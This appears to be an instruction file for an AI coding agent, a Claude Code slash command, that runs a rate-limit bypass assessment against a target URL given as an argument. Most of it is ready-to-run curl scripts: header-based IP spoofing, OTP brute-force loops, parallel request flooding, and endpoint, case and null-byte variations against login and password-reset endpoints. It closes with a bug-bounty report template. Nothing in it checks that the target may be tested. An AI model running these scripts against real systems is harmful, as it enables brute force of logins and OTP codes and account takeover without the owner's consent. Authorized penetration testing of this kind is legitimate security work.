# Rate Limit Bypass

Target: $ARGUMENTS

Execute a full rate limit bypass assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "rate-limit-bypass"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find endpoints where rate limiting matters:
- Login endpoint (brute force protection)
- OTP/2FA verification
- Password reset request
- Email verification resend
- API endpoints with quotas
- Search endpoints
- Account creation

---

## Phase 3 — Attack

### Attack 1 — IP Rotation via Headers
If rate limiting is IP-based, spoof IP via headers:
```bash
# Test each header:
for header in "X-Forwarded-For" "X-Real-IP" "X-Originating-IP" "CF-Connecting-IP" "True-Client-IP" "X-Client-IP" "Forwarded"; do
  echo -n "$header: "
  curl -s -X POST https://target.com/login \
    -H "$header: 1.2.3.4" \
    -d "username=admin&password=test$(date +%N)" | head -c 100
  echo
done
```

Increment IP to bypass per-IP limits:
```bash
for i in $(seq 1 20); do
  curl -s -X POST https://target.com/api/otp/verify \
    -H "X-Forwarded-For: 1.2.3.$i" \
    -d "otp=000$i" | grep -o '"error":"[^"]*"'
done
```

### Attack 2 — Email/Username Variation (Account Enumeration + Bypass)
For password reset rate limiting by email:
```bash
# Email variations that reach same inbox:
# attacker@gmail.com = a.ttacker@gmail.com = attacker+1@gmail.com
for i in $(seq 1 10); do
  curl -s -X POST https://target.com/forgot-password \
    -d "email=attacker+$i@gmail.com"
done
```

### Attack 3 — Null Byte / Special Character in Identifier
```bash
curl -s -X POST https://target.com/login \
  -d "username=admin%00&password=pass1"
curl -s -X POST https://target.com/login \
  -d "username=admin%20&password=pass1"
```

### Attack 4 — Parallel Request Flooding (no delay)
Send all requests simultaneously before rate limit kicks in:
```bash
seq 50 | xargs -P 50 -I {} curl -s -X POST https://target.com/api/otp \
  -H "Content-Type: application/json" \
  -d '{"otp":"12{}45"}' -o /tmp/otp_{}.txt
```

### Attack 5 — Endpoint Variation
Test if rate limit is per-endpoint:
```bash
# If /api/login is rate-limited, try:
for endpoint in /api/login /api/auth/login /api/v1/login /api/v2/login /login /auth/login; do
  code=$(curl -s -o /dev/null -w "%{http_code}" -X POST "https://target.com$endpoint" \
    -d "username=admin&password=test")
  echo "$code $endpoint"
done
```

### Attack 6 — Case Variation
```bash
curl -s -X POST https://target.com/API/LOGIN -d "username=admin&password=test"
curl -s -X POST https://target.com/Api/Login -d "username=admin&password=test"
```

### Attack 7 — Rate Limit via GraphQL Batching
(See graphql.md Attack 4-5 for batch/alias bypass)

---

## Phase 4 — Confirm

Confirmed if:
- More than expected number of requests succeed
- Rate limit can be bypassed by changing IP header value
- Different endpoint variation bypasses the limit
- Parallel requests succeed where sequential ones would be blocked

---

## Phase 5 — Report

No confirmed findings: print "No confirmed Rate Limit Bypass on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Rate Limit Bypass — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Which endpoint, which bypass technique worked, what it enables}

## Vulnerable Endpoint
{URL}

## Proof of Concept

### Bypass Command
```bash
{exact command showing bypass}
```

### Raw HTTP Request
```
{full request with bypass header/technique}
```

### Response Evidence
```
{show requests succeeding beyond expected limit}
```

## Impact
{Concrete — "Rate limit on OTP verification bypassed via X-Forwarded-For rotation, enabling brute force of 6-digit OTP (1,000,000 attempts) without lockout"}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Rate limit based on authenticated user identity, not IP. If IP-based, validate IP from network layer only (not user-supplied headers). Implement account lockout after N failed attempts.
```

---

## Phase 6 — Self-Update

Append new confirmed bypass techniques to C:\Users\Harikrishna_Valugond\.claude\commands\rate-limit-bypass.md.
